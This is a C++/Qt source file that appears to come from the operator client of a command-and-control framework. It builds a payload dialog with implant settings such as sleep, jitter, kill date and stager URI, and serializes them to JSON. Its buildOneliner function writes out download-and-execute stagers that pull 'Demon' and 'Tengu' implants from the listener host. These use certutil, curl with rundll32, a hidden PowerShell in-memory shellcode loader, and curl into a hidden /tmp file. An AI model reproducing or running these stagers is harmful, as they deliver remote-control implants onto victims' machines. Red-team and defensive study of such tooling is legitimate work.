    ConfigProxyHostLineEdit->setPlaceholderText( "e.g. 192.168.1.1 (leave blank = env vars)" );
    ConfigProxyPortLineEdit->setPlaceholderText( "e.g. 8080" );
    ConfigProxyUserLineEdit->setPlaceholderText( "username (optional)" );
    ConfigProxyPassLineEdit->setPlaceholderText( "password (optional)" );
    ConfigProxyPassLineEdit->setEchoMode( QLineEdit::Password );

    ConfigProxyTypeCombo->addItems( QStringList() << "HTTP" << "SOCKS5" );

    ConfigSleep->setFlags( Qt::NoItemFlags );
    ConfigJitter->setFlags( Qt::NoItemFlags );
    ConfigUserAgent->setFlags( Qt::NoItemFlags );
    ConfigHostHeader->setFlags( Qt::NoItemFlags );
    ConfigStagerURI->setFlags( Qt::NoItemFlags );
    ConfigKillDate->setFlags( Qt::NoItemFlags );
    ConfigWorkingHours->setFlags( Qt::NoItemFlags );
    ConfigProxyHost->setFlags( Qt::NoItemFlags );
    ConfigProxyPort->setFlags( Qt::NoItemFlags );
    ConfigProxyType->setFlags( Qt::NoItemFlags );
    ConfigProxyUser->setFlags( Qt::NoItemFlags );
    ConfigProxyPass->setFlags( Qt::NoItemFlags );

    ConfigSleepLineEdit->setObjectName( "ConfigItem" );
    ConfigJitterLineEdit->setObjectName( "ConfigItem" );
    ConfigUserAgentLineEdit->setObjectName( "ConfigItem" );
    ConfigHostHeaderLineEdit->setObjectName( "ConfigItem" );
    ConfigStagerURILineEdit->setObjectName( "ConfigItem" );
    ConfigKillDateLineEdit->setObjectName( "ConfigItem" );
    ConfigWorkingHoursLineEdit->setObjectName( "ConfigItem" );
    ConfigProxyHostLineEdit->setObjectName( "ConfigItem" );
    ConfigProxyPortLineEdit->setObjectName( "ConfigItem" );
    ConfigProxyTypeCombo->setObjectName( "ConfigItem" );
    ConfigProxyUserLineEdit->setObjectName( "ConfigItem" );
    ConfigProxyPassLineEdit->setObjectName( "ConfigItem" );

    ConfigSleep->setText( 0, "Sleep" );
    ConfigJitter->setText( 0, "Jitter" );
    ConfigUserAgent->setText( 0, "UserAgent" );
    ConfigHostHeader->setText( 0, "HostHeader" );
    ConfigStagerURI->setText( 0, "StagerURI" );
    ConfigKillDate->setText( 0, "KillDate" );
    ConfigWorkingHours->setText( 0, "WorkingHours" );
    ConfigProxyHost->setText( 0, "ProxyHost" );
    ConfigProxyPort->setText( 0, "ProxyPort" );
    ConfigProxyType->setText( 0, "ProxyType" );
    ConfigProxyUser->setText( 0, "ProxyUser" );
    ConfigProxyPass->setText( 0, "ProxyPass" );

    TreeConfig->setItemWidget( ConfigSleep,        1, ConfigSleepLineEdit );
    TreeConfig->setItemWidget( ConfigJitter,       1, ConfigJitterLineEdit );
    TreeConfig->setItemWidget( ConfigUserAgent,    1, ConfigUserAgentLineEdit );
    TreeConfig->setItemWidget( ConfigHostHeader,   1, ConfigHostHeaderLineEdit );
    TreeConfig->setItemWidget( ConfigStagerURI,    1, ConfigStagerURILineEdit );
    TreeConfig->setItemWidget( ConfigKillDate,     1, ConfigKillDateLineEdit );
    TreeConfig->setItemWidget( ConfigWorkingHours, 1, ConfigWorkingHoursLineEdit );
    TreeConfig->setItemWidget( ConfigProxyHost,    1, ConfigProxyHostLineEdit );
    TreeConfig->setItemWidget( ConfigProxyPort,    1, ConfigProxyPortLineEdit );
    TreeConfig->setItemWidget( ConfigProxyType,    1, ConfigProxyTypeCombo );
    TreeConfig->setItemWidget( ConfigProxyUser,    1, ConfigProxyUserLineEdit );
    TreeConfig->setItemWidget( ConfigProxyPass,    1, ConfigProxyPassLineEdit );

    prefillHostHeaderFromListener();
}

auto Payload::prefillHostHeaderFromListener() -> void
{
    if ( ! TreeConfig )
        return;

    QLineEdit* hostHeaderEdit = nullptr;
  for ( int i = 0; i < TreeConfig->topLevelItemCount(); ++i )
    {
        auto* item = TreeConfig->topLevelItem( i );
        if ( item && item->text( 0 ) == QStringLiteral( "HostHeader" ) )
        {
            hostHeaderEdit = qobject_cast<QLineEdit*>( TreeConfig->itemWidget( item, 1 ) );
            break;
        }
    }
    if ( ! hostHeaderEdit )
        return;

    QString fromListener;
    auto    listenerName = ComboListener->currentText().toStdString();
    for ( auto& l : MugenX::Teamserver.Listeners )
    {
        if ( l.Name != listenerName )
            continue;

        if ( l.Protocol == MugenSpace::Listener::PayloadHTTP.toStdString()
             || l.Protocol == MugenSpace::Listener::PayloadHTTPS.toStdString() )
        {
            try
            {
                auto http = std::any_cast<MugenSpace::Listener::HTTP>( l.Info );
                fromListener = http.HostHeader;
            }
            catch ( ... )
            {
            }
        }
        break;
    }

    if ( ! fromListener.isEmpty() && hostHeaderEdit->text().trimmed().isEmpty() )
        hostHeaderEdit->setText( fromListener );
}

auto Payload::GetConfigAsJson() -> QJsonDocument
{
    auto ConfigJson   = QJsonDocument();
    auto JsonObject   = QJsonObject();
    auto SubObjects   = map<QString, QJsonObject>();
    auto TreeIterator = QTreeWidgetItemIterator( TreeConfig );

    while ( *TreeIterator )
    {
        auto Parent  = QString();
        auto Name    = QString();
        auto ObjType = QString();
        auto Object  = ( QWidget* ) nullptr;

        if ( ( *TreeIterator )->parent() )
            Parent = ( *TreeIterator )->parent()->text( 0 );

        Name = ( *TreeIterator )->text( 0 );

        if ( TreeConfig->itemWidget( ( *TreeIterator ), 1 ) ) {
            ObjType = TreeConfig->itemWidget( ( *TreeIterator ), 1 )->metaObject()->className();
        }

        if ( Parent.isEmpty() )
        {
            if ( ! ObjType.isEmpty() )
            {
                Object = TreeConfig->itemWidget( ( *TreeIterator ), 1 );
                if ( ObjType.compare( "QComboBox" ) == 0 )
                {
                    JsonObject.insert( Name, QJsonValue::fromVariant( ( ( QComboBox* ) Object )->currentText() ) );
                }
                else if ( ObjType.compare( "QCheckBox" ) == 0 )
                {
                    JsonObject.insert( Name, QJsonValue::fromVariant( ( ( QCheckBox* ) Object )->isChecked() ) );
                }
                else if ( ObjType.compare( "QLineEdit" ) == 0 )
                {
                    JsonObject.insert( Name, QJsonValue::fromVariant( ( ( QLineEdit* ) Object )->text() ) );
                }
                else
                {
                    auto obj = ObjType.toStdString();

                    spdlog::error( "ObjType not found: {}", obj );

                    ++TreeIterator;
                    continue;
                }
            }
        }
        else
        {
            Object = TreeConfig->itemWidget( ( *TreeIterator ), 1 );
            if ( ObjType.compare( "QComboBox" ) == 0 )
            {
                SubObjects[ Parent ].insert( Name, QJsonValue::fromVariant( ( ( QComboBox* ) Object )->currentText() ) );
            }
            else if ( ObjType.compare( "QCheckBox" ) == 0 )
            {
                SubObjects[ Parent ].insert( Name, QJsonValue::fromVariant( ( ( QCheckBox* ) Object )->isChecked() ) );
            }
            else if ( ObjType.compare( "QLineEdit" ) == 0 )
            {
                SubObjects[ Parent ].insert( Name, QJsonValue::fromVariant( ( ( QLineEdit* ) Object )->text() ) );
            }
            else
            {
                auto obj = ObjType.toStdString();
                spdlog::error( "ObjType not found: {}", obj );

                ++TreeIterator;
                continue;
            }

        }

        ++TreeIterator;
    }

    for ( const auto& object : SubObjects ) {
        JsonObject.insert( object.first, object.second );
    }

    ConfigJson.setObject( JsonObject );

    return ConfigJson;
}

auto Payload::Start() -> void
{
    ComboAgentType->clear();
    ComboListener->clear();
    ComboFormat->clear();
    ComboArch->clear();
    ConsoleText->clear();
    TreeConfig->clear();

    retranslateUi();
    updateOneliner();

    PayloadDialog->exec();
}

auto Payload::buildOneliner() -> QString
{
    if ( !OnelineEdit ) return {};

    // resolve listener base URL
    QString base;
    auto listenerName = ComboListener->currentText().toStdString();
    for ( auto& l : MugenX::Teamserver.Listeners ) {
        if ( l.Name != listenerName ) continue;
        if ( l.Protocol == MugenSpace::Listener::PayloadHTTP.toStdString() ||
             l.Protocol == MugenSpace::Listener::PayloadHTTPS.toStdString() ) {
            try {
                auto http   = any_cast<MugenSpace::Listener::HTTP>( l.Info );
                auto host   = http.HostBind;
                auto port   = ( http.PortConn.isEmpty() || http.PortConn == "0" ) ? http.PortBind : http.PortConn;
                QString scheme = ( l.Protocol == MugenSpace::Listener::PayloadHTTPS.toStdString() ) ? "https" : "http";
                base = scheme + "://" + host + ":" + port;
            } catch ( ... ) {}
        }
        break;
    }

    if ( base.isEmpty() ) return {};

    auto agent  = ComboAgentType->currentText();
    auto format = ComboFormat->currentText();

    if ( agent == "Demon" ) {
        if ( format == "Windows Exe" )
            return QString( "certutil.exe -urlcache -f %1/demon.exe %%TEMP%%\\demon.exe && %%TEMP%%\\demon.exe" ).arg( base );
        if ( format == "Windows Dll" )
            return QString( "curl -s %1/demon.dll -o %%TEMP%%\\demon.dll && rundll32 %%TEMP%%\\demon.dll,DllMain" ).arg( base );
        if ( format == "Windows Shellcode" )
            return QString( "powershell -nop -w hidden -c \"$b=[System.Net.WebClient]::new().DownloadData('%1/demon.bin');$m=[System.Runtime.InteropServices.Marshal];$p=$m::AllocHGlobal($b.Length);$m::Copy($b,0,$p,$b.Length);$f=$m::GetDelegateForFunctionPointer($p,[Action]);$f.Invoke()\"" ).arg( base );
    }

    if ( agent == "Tengu" ) {
        if ( format == "Linux Stager" )
            return QString( "curl -sL %1/tengu-stager.elf -o /tmp/.s && chmod +x /tmp/.s && /tmp/.s" ).arg( base );
        return QString( "curl -sL %1/tengu -o /tmp/.t && chmod +x /tmp/.t && /tmp/.t" ).arg( base );
    }

    return {};
}

auto Payload::updateOneliner() -> void
{
    if ( !OnelineEdit ) return;
    auto line = buildOneliner();
    OnelineEdit->setText( line );
    OnelineEdit->setCursorPosition( 0 );
    CopyButton->setEnabled( !line.isEmpty() );
}
